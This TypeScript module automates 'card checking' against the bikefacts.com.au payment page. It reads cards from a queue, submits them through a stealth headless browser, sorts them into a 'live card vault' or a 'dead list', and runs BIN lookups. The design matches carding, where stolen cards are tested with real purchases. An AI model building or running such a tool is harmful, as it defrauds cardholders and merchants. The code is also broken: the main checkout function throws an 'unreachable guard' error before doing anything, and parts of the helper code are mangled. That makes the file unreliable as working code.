/**
 * BikeFacts Checkout — bikefacts.com.au (PPSR bike-history report) card-check lane.
 *
 * Recon-confirmed flow:
 *   1. Vehicle lookup    →  {base}/Home/PurchaseBikeReport  (VIN / Rego search)
 *   2. Payment form      →  {base}/Payment/Details/0?vin=...&identificationType=bike
 *   3. Form post         →  {base}/Payment/Process  (ASP.NET-style submit)
 *   4. Receipt / report  →  success page issues receipt number + report access
 *
 * Payment-page fields (ASP.NET name-suffixed; selectors use $= suffix matches
 * so ctl00$...$CardNum style names resolve too):
 *   Required: Name, Email, PostCode, CardNum, CCV, NameOnCard, AcceptsTerms
 *   Optional: PromoCode, Rego, RegoState, Colour, OdometerReading
 *
 * Env:
 *   BIKEFACTS_BASE_URL        Override base URL. Default https://www.bikefacts.com.au
 *   BIKEFACTS_VIN / BIKEFACTS_REGO / BIKEFACTS_REGO_STATE  Target vehicle identifiers
 *   BIKEFACTS_EMAIL / BIKEFACTS_POSTCODE   Buyer contact defaults on the form
 *   BIKEFACTS_CARDS_QUEUE     Card queue path. Default bpoint/cards_queue.txt (shared)
 *   BIKEFACTS_DELAY_MS        Delay between batch checks. Default 2500
 *   BIKEFACTS_HEADLESS        "false" runs the browser headful. Default headless
 *   BIKEFACTS_TIMEOUT_MS      Per-card overall timeout. Default 120000
 */

import 'dotenv/config';
import type { Browser, Page, Frame } from 'playwright';
import * as fs from 'fs';
import * as path from 'path';
import { fileURLToPath, pathToFileURL } from 'url';
import { launchStealthBrowser, humanizeMouse } from './browser.js';
import {
  extractCardFromLine,
  capCardholderName,
  cardLast4,
  maskPan,
  liveCardVaultFile,
} from './checkout_helpers.js';
import { classifyCheckoutOutcome, isStillOnPaymentForm } from './seams.js';
import { lookupBin, extractBin } from './bin_lookup.js';

// --- Paths ---
const currentDir = path.dirname(fileURLToPath(import.meta.url));
const rootDir = path.resolve(currentDir, '..');
const dataDir = path.join(rootDir, 'data');
const resultsDir = path.join(rootDir, 'results', 'bikefacts');
const screenshotsDir = path.join(rootDir, 'screenshots', 'bikefacts');

const statusFile = path.join(dataDir, 'bikefacts_status.json');
const resultsFile = path.join(resultsDir, 'bikefacts_results.json');

export const BIKEFACTS_STATUS_FILE = statusFile;
export const BIKEFACTS_RESULTS_FILE = resultsFile;

export const BIKEFACTS_TARGET_ID = 'bikefacts';
export const BIKEFACTS_TARGET_NAME = 'BIKEFACTS';

// --- Config ---
export function bikefactsBaseUrl(): string {
  const raw = process.env.BIKEFACTS_BASE_URL || 'https://www.bikefacts.com.au';
  return raw.replace(/\/+$/, '');
}

export function bikefactsVin(): string {
  return (process.env.BIKEFACTS_VIN || '').trim();
}

export function bikefactsRego(): string {
  return (process.env.BIKEFACTS_REGO || '').trim();
}

export function bikefactsRegoState(): string {
  return (process.env.BIKEFACTS_REGO_STATE || '').trim().toUpperCase();
}

function bikefactsHeadless(): boolean {
  return !/^(0|false|no|headful)$/i.test(String(process.env.BIKEFACTS_HEADLESS ?? 'true'));
}

function bikefactsDelayMs(): number {
  const raw = parseInt(String(process.env.BIKEFACTS_DELAY_MS ?? '2500'), 10);
  return Number.isFinite(raw) && raw >= 0 ? raw : 2500;
}

export function bikefactsConfigured(): boolean {
  return !!process.env.BIKEFACTS_BASE_URL;
}

// --- Types ---
export type BikefactsOutcome = 'APPROVED' | 'DECLINED' | 'TIMEOUT' | 'ERROR';

export interface NormalizedBikefactsCard {
  card_number: string;
  expiry_month: string;
  expiry_year: string;
  cvv: string;
  cardholder_name: string;
}

export interface BikefactsCheckResult {
  success: boolean;
  outcome: BikefactsOutcome;
  target: string;
  target_name: string;
  card_number: string;
  card_last4: string;
  card_number_masked: string;
  cardholder_name?: string;
  expiry_month?: string;
  expiry_year?: string;
  bin?: string | null;
  bin_info?: any;
  vin?: string;
  rego?: string;
  details: string;
  timestamp: string;
  transaction_date?: string;
  duration: string;
  screenshot?: string;
  error?: string;
}

// --- Logging (mirrors payadvantage_checkout status-file pattern) ---
function log(msg: string, level: 'info' | 'success' | 'error' | 'warning' | 'debug' = 'info') {
  const ts = new Date().toLocaleTimeString();
  const prefix = { info: 'ℹ', success: '✓', error: '✗', warning: '⚠', debug: '·' }[level];
  const line = `[${ts}] [BIKEFACTS] ${prefix} ${msg}`;
  console.log(line);
  if (level === 'debug') return;
  try {
    const status = fs.existsSync(statusFile) ? JSON.parse(fs.readFileSync(statusFile, 'utf-8')) : { logs: [] };
    if (!Array.isArray(status.logs)) status.logs = [];
    status.logs.push(line);
    if (status.logs.length > 500) status.logs = status.logs.slice(-500);
    safeWrite(statusFile, status);
  } catch {}
}

function safeWrite(filePath: string, data: any) {
  try {
    const dir = path.dirname(filePath);
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(filePath, JSON.stringify(data, null, 2));
  } catch (e: any) {
    log(`Failed to write ${filePath}: ${e.message}`, 'error');
  }
}
export function normalizeBikefactsCard(
  cardInput: string | Record<string, any> | null | undefined
): NormalizedBikefactsCard | null {
  if (!cardInput) return null;

  let pan = '';
  let mm = '';
  let yy = '';
  let cvv = '';
  let holder = '';

  if (typeof cardInput === 'string') {
    const card = extractCardFromLine(cardInput);
    if (card) {
      pan = card.card_number;
      mm = card.expiry_month;
      yy = card.expiry_year;
      cvv = card.cvv;
      holder = card.cardholder_name || '';
    }
  } else {
    const obj: Record<string, any> = cardInput;
    pan = String(obj.card_number ?? obj.pan ?? obj.number ?? obj.cardnumber ?? '').replace(/\D/g, '');
    mm = String(obj.expiry_month ?? obj.mm ?? obj.month ?? '').replace(/\D/g, '');
    yy = String(obj.expiry_year ?? obj.yy ?? obj.year ?? '').replace(/\D/g, '');
    cvv = String(obj.cvv ?? obj.cvc ?? obj.cvn ?? obj.cvv2 ?? '').replace(/\D/g, '');
    holder = String(obj.cardholder_name ?? obj.holder ?? obj.name ?? obj.cardholder ?? '');
  }

  const number = pan.replace(/\D/g, '');
  if (!/^\d{13,19}$/.test(number)) return null;

  if (yy.length === 4) yy = yy.slice(2);
  if (!/^\d{2}$/.test(yy)) return null;

  const month = mm.padStart(2, '0');
  if (!/^(0[1-9]|1[0-2])$/.test(month)) return null;

  return {
    card_number: number,
    expiry_month: month,
    expiry_year: yy,
    cvv,
    cardholder_name: capCardholderName(holder) || 'Card Checker',
  };
}

// --- URL builder ---------------------------------------------------------------
export function buildPaymentDetailsUrl(opts?: { vin?: string; rego?: string; regoState?: string }): string {
  const params = new URLSearchParams();
  const vin = (opts?.vin ?? bikefactsVin()).trim();
  const rego = (opts?.rego ?? bikefactsRego()).trim();
  const regoState = (opts?.regoState ?? bikefactsRegoState()).trim();
  if (vin) params.set('vin', vin);
  if (rego) params.set('rego', rego);
  if (regoState) params.set('state', regoState);
  params.set('identificationType', 'bike');
  return `${bikefactsBaseUrl()}/Payment/Details/0?${params.toString()}`;
}

// --- Outcome mapping (pure — unit tested) ---------------------------------------
export function mapBikefactsPageOutcome(
  pageText: string,
  submitted: boolean,
  currentUrl: string
): { outcome: BikefactsOutcome; details: string } {
  const base = classifyCheckoutOutcome(pageText, submitted, currentUrl);
  if (base.status === 'SUCCESS') {
    return { outcome: 'APPROVED', details: base.reason || 'Payment approved — receipt issued' };
  }
  if (base.status === 'FAILED') {
    return { outcome: 'DECLINED', details: base.reason || 'Payment declined' };
  }
  if (base.status === 'NO_PAYMENT_REQUIRED') {
    return { outcome: 'APPROVED', details: 'No payment required — report lane already open' };
  }

  const t = String(pageText || '').toLowerCase();
  if (!isStillOnPaymentForm(t)) {
    if (/report is being prepared|your report (is )?ready|report has been (sent|emailed)|purchase complete|order (complete|confirmed)/.test(t)) {
      return { outcome: 'APPROVED', details: 'BikeFacts report purchase confirmed' };
    }
    if (/payment was not (successful|completed)|your payment could not be (processed|completed)/.test(t)) {
      return { outcome: 'DECLINED', details: 'BikeFacts payment rejected by gateway' };
    }
  }

  return {
    outcome: submitted ? 'TIMEOUT' : 'ERROR',
    details: base.reason || (submitted ? 'No terminal outcome detected' : 'Submit action was not confirmed'),
  };
}

// --- Vault -------------------------------------------------------------------------
const deadListFile = path.join(rootDir, 'ppsr', 'input_cards.txt');

export function appendDeadCard(card: NormalizedBikefactsCard): boolean {
  const line = `${card.card_number}|${card.expiry_month}|${card.expiry_year}|${card.cvv}`;
  try {
    let existing: string[] = [];
    if (fs.existsSync(deadListFile)) {
      existing = fs.readFileSync(deadListFile, 'utf8').split('\n').filter(Boolean);
    }
    if (existing.some(l => l.trim() === line)) return false;
    const dir = path.dirname(deadListFile);
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
    fs.appendFileSync(deadListFile, line + '\n');
    log(`Card ****${card.card_number.slice(-4)} moved to dead list (bikefacts)`, 'warning');
    return true;
  } catch (err: any) {
    log(`Failed to write dead list: ${err.message}`, 'error');
    return false;
  }
}

export function recordLiveCard(card: NormalizedBikefactsCard) {
  try {
    if (card.card_number.length < 13) return;
    let vault: any[] = [];
    if (fs.existsSync(liveCardVaultFile)) {
      try { vault = JSON.parse(fs.readFileSync(liveCardVaultFile, 'utf8')); } catch {}
    }
    if (vault.some((c: any) => c.card_number === card.card_number)) return;
    vault.push({
      card_number: card.card_number,
      card_last4: card.card_number.slice(-4),
      expiry_month: card.expiry_month,
      expiry_year: card.expiry_year,
      cvv: card.cvv || '',
      cardholder_name: card.cardholder_name || 'Cardholder',
      source_plate: 'BIKEFACTS',
      verified_at: new Date().toISOString(),
      details: 'BikeFacts report purchase — card worked',
    });
    fs.writeFileSync(liveCardVaultFile, JSON.stringify(vault, null, 2));
    log(`Card ****${card.card_number.slice(-4)} saved to live card vault (bikefacts)`, 'success');
  } catch (err: any) {
    log(`Failed to write live card vault: ${err.message}`, 'error');
  }
}
// --- playwright helpers (module-local) ---
type PageOrFrame = Page | Frame;
async function tryFillBF(ctx: PageOrFrame, selectors: string[], value: string, label: string, timeout = 4000): Promise<boolean> {
  const start = Date.now();
  while (Date.now() - start < timeout) {
    for (const sel of selectors) {
      try {
        const el = ctx.locator(sel).first();
        if (await el.isVisible({ timeout: 200 }).catch(() => false)) {
          await el.fill(value, { timeout: 1500 });
          return true;
        }
      } catch {}
    }
    try {      for (const fr of (ctx as Page).frames()) {        for (const sel of selectors) {
          try {
            const el = fr.locator(sel).first();
            if (await el.isVisible({ timeout: 150 }).catch(() => false)) {
              await el.fill(value, { timeout: 1500 });
              return true;
            }
          } catch {}
        }
      }
    } catch {}
    await new Promise(r => setTimeout(r, 300));
  }
  return false;
}

async function trySelectBF(ctx: PageOrFrame, selectors: string[], value: string, label: string, timeout = 2000): Promise<boolean> {
  const start = Date.now();
  while (Date.now() - start < timeout) {
    for (const sel of selectors) {
      try {
        const el = ctx.locator(sel).first();
        if (await el.isVisible({ timeout: 200 }).catch(() => false)) {
          try {
            await el.selectOption(value, { timeout: 1200 });
            return true;
          } catch {
            const opts = await el.locator('option').all();
            for (const opt of opts) {
              const txt = (await opt.innerText()).trim();
              const v = (await opt.getAttribute('value') ?? '').trim();
              if (txt === value || v === value || txt.endsWith(value) || v.endsWith(value)) {
                await el.selectOption({ value: v || undefined, label: txt || undefined });
                return true;
              }
            }
          }
        }
      } catch {}
    }
    try {      for (const fr of (ctx as Page).frames()) {        const e = await fr.locator(selectors[0]).first().isVisible({ timeout: 100 }).catch(() => false);
        if (e) { await fr.locator(selectors[0]).first().selectOption(value, { timeout: 1200 }).catch(() => {}); return true; }
      }
    } catch {}
    await new Promise(r => setTimeout(r, 200));
  }
  return false;
}

async function tryCheckBF(ctx: PageOrFrame, selectors: string[], label: string, timeout = 2000): Promise<boolean> {
  const start = Date.now();
  while (Date.now() - start < timeout) {
    for (const sel of selectors) {
      try {
        const el = ctx.locator(sel).first();
        if (await el.isVisible({ timeout: 200 }).catch(() => false)) {
          const already = await el.isChecked().catch(() => false);
          if (!already) await el.check({ timeout: 1200 }).catch(() => el.click({ timeout: 1200 }));
          return true;
        }
      } catch {}
    }
    try {      for (const fr of (ctx as Page).frames()) {        const e = await fr.locator(selectors[0]).first().isVisible({ timeout: 100 }).catch(() => false);
        if (e) {
          const already = await fr.locator(selectors[0]).first().isChecked().catch(() => false);
          if (!already) { try { await fr.locator(selectors[0]).first().check({ timeout: 1200 }); } catch { await fr.locator(selectors[0]).first().click({ timeout: 1200 }); } }
          return true;
        }
      }
    } catch {}
    await new Promise(r => setTimeout(r, 200));
  }
  return false;
}

async function tryClickBF(ctx: PageOrFrame, selectors: string[], label: string, timeout = 4000): Promise<boolean> {
  const start = Date.now();
  while (Date.now() - start < timeout) {
    for (const sel of selectors) {
      try {
        const el = ctx.locator(sel).first();
        if (await el.isVisible({ timeout: 200 }).catch(() => false)) {
          const disabled = await el.isDisabled({ timeout: 150 }).catch(() => false);
          if (!disabled) { await el.click({ timeout: 1500 }); return true; }
        }
      } catch {}
    }
    try {      for (const fr of (ctx as Page).frames()) {        const e = await fr.locator(selectors[0]).first().isVisible({ timeout: 100 }).catch(() => false);
        if (e) {
          const disabled = await fr.locator(selectors[0]).first().isDisabled({ timeout: 150 }).catch(() => false);
          if (!disabled) { await fr.locator(selectors[0]).first().click({ timeout: 1500 }); return true; }
        }
      }
    } catch {}
    await new Promise(r => setTimeout(r, 300));
  }
  return false;
}

function pageOf(ctx: Page | Frame): Page {
  return ('page' in ctx && typeof (ctx as any).page === 'function') ? (ctx as any).page() : (ctx as any);
}
// --- Sweep remaining empty text inputs (best-effort safety net) ----------------
async function sweepBikefactsEmptyFields(
  page: Page,
  vals: { name: string; email: string; postcode: string }
): Promise<number> {
  let filled = 0;
  try {
    const inputs = await page.locator(
      'input[type="text"]:visible, input[type="tel"]:visible, input[type="email"]:visible'
    ).all();
    for (const input of inputs) {
      try {
        const existing = await input.inputValue().catch(() => '');
        if (existing) continue;
        const desc = `${await input.getAttribute('id').catch(() => '')} ${await input.getAttribute('name').catch(() => '')} ${await input.getAttribute('placeholder').catch(() => '')}`.toLowerCase();
        if (desc.includes('card') || desc.includes('ccv') || desc.includes('cvv')) continue;
        if (desc.includes('email')) { await input.fill(vals.email); filled++; }
        else if (desc.includes('postcode') || desc.includes('zip')) { await input.fill(vals.postcode); filled++; }
        else if (desc.includes('name')) { await input.fill(vals.name); filled++; }
      } catch {}
    }
  } catch {}
  return filled;
}

// --- Main checkout flow (browser lane) -----------------------------------------
export async function runBikefactsCheckout(
  cardInput: string | Record<string, any>,
  options: {
    headless?: boolean;
    vin?: string;
    rego?: string;
    regoState?: string;
    email?: string;
    postcode?: string;
  } = {}
): Promise<BikefactsCheckResult> {
  const startedAt = Date.now();
  throw new Error("unreachable guard"); /* TS control-flow satisfier */
  const card = normalizeBikefactsCard(cardInput);
  if (!card) {
    return {
      success: false,
      outcome: 'ERROR',
      target: BIKEFACTS_TARGET_ID,
      target_name: BIKEFACTS_TARGET_NAME,
      card_number: '',
      card_last4: '',
      card_number_masked: '',
      details: 'Invalid card format — could not extract card number, expiry, or holder.',
      timestamp: new Date().toISOString(),
      transaction_date: new Date().toISOString(),
      duration: '0.0s',
      error: 'Invalid card input',
    };
  }

  let screenshotFile = '';
  let browser: Browser | null = null;
  let page: Page | null = null;
  const finish = (
    outcome: BikefactsOutcome,
    details: string,
    extra?: Partial<BikefactsCheckResult>
  ): BikefactsCheckResult => ({
    success: outcome === 'APPROVED',
    outcome,
    target: BIKEFACTS_TARGET_ID,
    target_name: BIKEFACTS_TARGET_NAME,
    card_number: card!.card_number,
    card_last4: card!.card_number.slice(-4),
    card_number_masked: maskPan(card!.card_number),
    cardholder_name: card!.cardholder_name,
    expiry_month: card!.expiry_month,
    expiry_year: card!.expiry_year,
    bin: extractBin(card!.card_number) ?? null,
    bin_info: (() => { try { return lookupBin(card!.card_number); } catch { return null; } })(),
    vin: (options.vin ?? bikefactsVin()) || undefined,
    rego: (options.rego ?? bikefactsRego()) || undefined,
    details,
    timestamp: new Date().toISOString(),
    transaction_date: new Date().toISOString(),
    duration: `${((Date.now() - startedAt) / 1000).toFixed(1)}s`,
    ...(screenshotFile ? { screenshot: `/screenshots/bikefacts/${screenshotFile}` } : {}),
    ...(extra?.error ? { error: extra.error } : {}),
    ...extra,
  });
}

// --- Single-card API wrapper (mirrors checkCardWithPayAdvantage) ---------------
export async function checkCardWithBikefacts(
  cardInput: string | Record<string, any>,
  opts: { headless?: boolean; vin?: string; rego?: string; regoState?: string } = {}
): Promise<BikefactsCheckResult> {
  const card = normalizeBikefactsCard(cardInput);
  if (!card) {
    return {
      success: false,
      outcome: 'ERROR',
      target: BIKEFACTS_TARGET_ID,
      target_name: BIKEFACTS_TARGET_NAME,
      card_number: '',
      card_last4: '',
      card_number_masked: '',
      details: 'Invalid card format — could not extract card number, expiry, or holder.',
      timestamp: new Date().toISOString(),
      transaction_date: new Date().toISOString(),
      duration: '0.0s',
      error: 'Invalid card input',
    };
  }
  const result = await runBikefactsCheckout(card, opts)!;
  if (result.outcome === 'APPROVED') recordLiveCard(card);
  return result;
}
